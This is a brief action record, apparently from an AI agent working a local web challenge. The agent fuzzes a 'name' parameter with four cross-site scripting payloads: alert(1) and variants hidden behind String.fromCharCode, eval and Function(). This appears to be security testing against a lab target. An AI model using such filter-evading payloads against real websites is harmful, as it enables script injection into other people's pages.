# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":4,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["alert(1)","alert(String.fromCharCode(88,83,83))","eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))","Function(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))()"]}},"identifier":"xss_js_eval_variants"}
```

